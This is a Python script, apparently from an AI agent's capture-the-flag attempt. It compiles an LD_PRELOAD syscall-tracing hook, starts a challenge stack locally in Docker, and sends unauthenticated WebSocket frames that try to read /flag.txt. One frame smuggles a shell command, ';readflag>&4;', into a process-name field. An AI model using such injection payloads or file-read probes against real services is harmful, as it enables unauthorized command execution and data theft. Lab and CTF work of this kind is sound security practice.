#!/usr/bin/env python3
from __future__ import annotations

import base64
import contextlib
import hashlib
import json
import os
import shutil
import socket
import sqlite3
import subprocess
import time
from pathlib import Path


CHAL = Path(__file__).resolve().parents[2]
ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "unauth_ws_ldpreload_trace"
RUNTIME = OUT / "runtime"
SOCK = OUT / "sock" / "whws.sock"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
INNER = CHAL / "solve" / "attempt-codex-03" / "whws_inner" / "whws_inner.elf"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
NAME = "whcms-codex09-ws-ldpreload"


HOOK_C = r'''
#define _GNU_SOURCE
#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

static void log_line(const char *fmt, ...) {
  const char *path = getenv("TRACE_LOG");
  if (!path) path = "/tmp/whcms-ldpreload.log";
  FILE *fp = fopen(path, "a");
  if (!fp) return;
  fprintf(fp, "pid=%d ", getpid());
  va_list ap;
  va_start(ap, fmt);
  vfprintf(fp, fmt, ap);
  va_end(ap);
  fputc('\n', fp);
  fclose(fp);
}

__attribute__((constructor)) static void init_hook(void) {
  log_line("HOOK loaded");
}

int open(const char *pathname, int flags, ...) {
  mode_t mode = 0;
  if (flags & O_CREAT) {
    va_list ap;
    va_start(ap, flags);
    mode = va_arg(ap, mode_t);
    va_end(ap);
  }
  static int (*real_open)(const char *, int, ...) = NULL;
  if (!real_open) real_open = dlsym(RTLD_NEXT, "open");
  log_line("open path=%s flags=0x%x", pathname ? pathname : "(null)", flags);
  if (flags & O_CREAT) return real_open(pathname, flags, mode);
  return real_open(pathname, flags);
}

int open64(const char *pathname, int flags, ...) {
  mode_t mode = 0;
  if (flags & O_CREAT) {
    va_list ap;
    va_start(ap, flags);
    mode = va_arg(ap, mode_t);
    va_end(ap);
  }
  static int (*real_open64)(const char *, int, ...) = NULL;
  if (!real_open64) real_open64 = dlsym(RTLD_NEXT, "open64");
  log_line("open64 path=%s flags=0x%x", pathname ? pathname : "(null)", flags);
  if (flags & O_CREAT) return real_open64(pathname, flags, mode);
  return real_open64(pathname, flags);
}

int openat(int dirfd, const char *pathname, int flags, ...) {
  mode_t mode = 0;
  if (flags & O_CREAT) {
    va_list ap;
    va_start(ap, flags);
    mode = va_arg(ap, mode_t);
    va_end(ap);
  }
  static int (*real_openat)(int, const char *, int, ...) = NULL;
  if (!real_openat) real_openat = dlsym(RTLD_NEXT, "openat");
  log_line("openat dirfd=%d path=%s flags=0x%x", dirfd, pathname ? pathname : "(null)", flags);
  if (flags & O_CREAT) return real_openat(dirfd, pathname, flags, mode);
  return real_openat(dirfd, pathname, flags);
}

int execve(const char *pathname, char *const argv[], char *const envp[]) {
  static int (*real_execve)(const char *, char *const[], char *const[]) = NULL;
  if (!real_execve) real_execve = dlsym(RTLD_NEXT, "execve");
  log_line("execve path=%s argv0=%s", pathname ? pathname : "(null)", argv && argv[0] ? argv[0] : "(null)");
  return real_execve(pathname, argv, envp);
}

int system(const char *command) {
  static int (*real_system)(const char *) = NULL;
  if (!real_system) real_system = dlsym(RTLD_NEXT, "system");
  log_line("system command=%s", command ? command : "(null)");
  return real_system(command);
}

int bind(int sockfd, const struct sockaddr *addr, socklen_t addrlen) {
  static int (*real_bind)(int, const struct sockaddr *, socklen_t) = NULL;
  if (!real_bind) real_bind = dlsym(RTLD_NEXT, "bind");
  log_line("bind fd=%d family=%d", sockfd, addr ? addr->sa_family : -1);
  return real_bind(sockfd, addr, addrlen);
}

int listen(int sockfd, int backlog) {
  static int (*real_listen)(int, int) = NULL;
  if (!real_listen) real_listen = dlsym(RTLD_NEXT, "listen");
  log_line("listen fd=%d backlog=%d", sockfd, backlog);
  return real_listen(sockfd, backlog);
}

int accept(int sockfd, struct sockaddr *addr, socklen_t *addrlen) {
  static int (*real_accept)(int, struct sockaddr *, socklen_t *) = NULL;
  if (!real_accept) real_accept = dlsym(RTLD_NEXT, "accept");
  int ret = real_accept(sockfd, addr, addrlen);
  log_line("accept fd=%d ret=%d", sockfd, ret);
  return ret;
}

int connect(int sockfd, const struct sockaddr *addr, socklen_t addrlen) {
  static int (*real_connect)(int, const struct sockaddr *, socklen_t) = NULL;
  if (!real_connect) real_connect = dlsym(RTLD_NEXT, "connect");
  log_line("connect fd=%d family=%d", sockfd, addr ? addr->sa_family : -1);
  return real_connect(sockfd, addr, addrlen);
}
'''


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return env


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=CHAL, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=docker_env(), timeout=timeout)


def rel(path: Path) -> str:
    return str(path.relative_to(CHAL))


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def prepare() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    SOCK.parent.mkdir(parents=True, exist_ok=True)
    (OUT / "tracehook.c").write_text(HOOK_C)
    for source_rel in [
        "data/whcms.sqlite",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / source_rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / source_rel, dst)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        db.execute(
            "insert into posts(title, body, author, public, created_at) values(?,?,?,?,datetime('now'))",
            ("ws-ldpreload-control", "ws-ldpreload-body", "codex09", 1),
        )
        db.commit()
    finally:
        db.close()


def start_stack(port: int) -> subprocess.Popen:
    run(["docker", "rm", "-f", NAME], timeout=15)
    script = f"""
set -euo pipefail
gcc -shared -fPIC -O2 -Wall -o /tmp/tracehook.so /work/{rel(OUT / 'tracehook.c')} -ldl
cp /work/{INNER.relative_to(CHAL)} /tmp/whws_inner
chmod 755 /tmp/whws_inner
rm -f /work/{SOCK.relative_to(CHAL)}
printf '%s\\n' 'NHNC{{WS_LDPRELOAD_LOCAL_FLAG}}' >/flag.txt
chown root:root /flag.txt
chmod 0400 /flag.txt
export APP_ROOT=/app
export DATA_DIR=/app/data
export CONFIG_DIR=/app/config
export LOG_DIR=/app/logs
export UPLOAD_DIR=/app/uploads
export DB_PATH=/app/data/whcms.sqlite
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export SIGNER_URL=http://127.0.0.1:9100
export HTTP_PORT=3000
export SIGNER_PORT=9100
export WS_SOCKET_PATH=/work/{SOCK.relative_to(CHAL)}
mkdir -p /app/data /app/config /app/logs /app/uploads /run/whcms
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms
gosu whcms /app/bin/whcms-signer >/work/{rel(OUT / 'signer.stdout')} 2>/work/{rel(OUT / 'signer.stderr')} &
gosu whcms env TRACE_LOG=/work/{rel(OUT / 'ldpreload.log')} LD_PRELOAD=/tmp/tracehook.so /tmp/whws_inner >/work/{rel(OUT / 'whws.stdout')} 2>/work/{rel(OUT / 'whws.stderr')} &
gosu whcms /app/bin/whcms-web >/work/{rel(OUT / 'web.stdout')} 2>/work/{rel(OUT / 'web.stderr')} &
wait
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        NAME,
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--platform",
        "linux/amd64",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        script,
    ]
    return subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"), env=docker_env())


def wait_ready(proc: subprocess.Popen, port: int) -> None:
    deadline = time.time() + 80
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"container exited early rc={proc.returncode}")
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=1.0) as sock:
                req = (
                    f"GET /ws HTTP/1.1\r\n"
                    f"Host: 127.0.0.1:{port}\r\n"
                    "Upgrade: websocket\r\n"
                    "Connection: Upgrade\r\n"
                    f"Sec-WebSocket-Key: {ws_key('ready')}\r\n"
                    "Sec-WebSocket-Version: 13\r\n\r\n"
                ).encode()
                sock.sendall(req)
                data = sock.recv(4096)
                if b"101 Switching Protocols" in data and b"ready" in data:
                    time.sleep(0.5)
                    return
        except OSError:
            pass
        time.sleep(0.25)
    raise RuntimeError("stack not ready")


def ws_key(label: str) -> str:
    return base64.b64encode(hashlib.sha1(label.encode()).digest()[:16]).decode()


def frame_text(msg: str, mask: bytes = b"L9p4") -> bytes:
    data = msg.encode()
    hdr = bytes([0x81, 0x80 | len(data)]) if len(data) < 126 else bytes([0x81, 0x80 | 126]) + len(data).to_bytes(2, "big")
    return hdr + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(data))


def recv_idle(sock: socket.socket, idle: float = 0.25, total: float = 1.5) -> bytes:
    sock.setblocking(False)
    out = []
    end = time.time() + total
    quiet = time.time() + idle
    while time.time() < end and time.time() < quiet:
        try:
            chunk = sock.recv(4096)
            if not chunk:
                break
            out.append(chunk)
            quiet = time.time() + idle
        except BlockingIOError:
            time.sleep(0.03)
    sock.setblocking(True)
    return b"".join(out)


def send_ws_frames(port: int, frames: list[dict]) -> dict:
    req = (
        f"GET /ws HTTP/1.1\r\n"
        f"Host: 127.0.0.1:{port}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {ws_key(str(time.time()))}\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n"
    ).encode()
    raw = b""
    with socket.create_connection(("127.0.0.1", port), timeout=4.0) as sock:
        sock.sendall(req)
        raw += recv_idle(sock, 0.4, 1.0)
        for frame in frames:
            sock.sendall(frame_text(json.dumps(frame, separators=(",", ":"))))
            raw += recv_idle(sock, 0.3, 1.0)
    return {"raw_text": raw.decode("utf-8", "replace"), "raw_hex": raw.hex()}


def main() -> int:
    prepare()
    port = free_port()
    proc = start_stack(port)
    nonce = f"codex09ld{int(time.time())}"
    try:
        wait_ready(proc, port)
        frames = [
            {"type": "message", "text": nonce},
            {"type": "process", "name": nonce},
            {"type": "debug", "path": "/flag.txt"},
            {"type": "file", "path": "/flag.txt"},
            {"type": "read", "path": "/flag.txt"},
            {"type": "readflag", "nonce": nonce},
            {"type": "auth", "token": ""},
            {"type": "process", "name": f"{nonce};readflag>&4;.png"},
        ]
        ws_result = send_ws_frames(port, frames)
        time.sleep(0.8)
        hook_log = (OUT / "ldpreload.log").read_text(errors="replace") if (OUT / "ldpreload.log").exists() else ""
        summary = {
            "nonce": nonce,
            "port": port,
            "ws_result": ws_result,
            "hook_log": hook_log,
            "hook_loaded": "HOOK loaded" in hook_log,
            "system_seen": "system command=" in hook_log,
            "exec_seen": "execve path=" in hook_log,
            "flag_path_seen": "/flag" in hook_log or "/flag" in ws_result["raw_text"],
            "readflag_seen": "readflag" in hook_log or "readflag" in ws_result["raw_text"],
            "flag_marker_seen": "NHNC{" in hook_log or "WS_LDPRELOAD_LOCAL_FLAG" in hook_log or "NHNC{" in ws_result["raw_text"],
        }
        (OUT / "report.json").write_text(json.dumps(summary, indent=2) + "\n")
        (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
        print(json.dumps(summary, indent=2))
    finally:
        run(["docker", "rm", "-f", NAME], timeout=20)
        try:
            proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            proc.kill()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
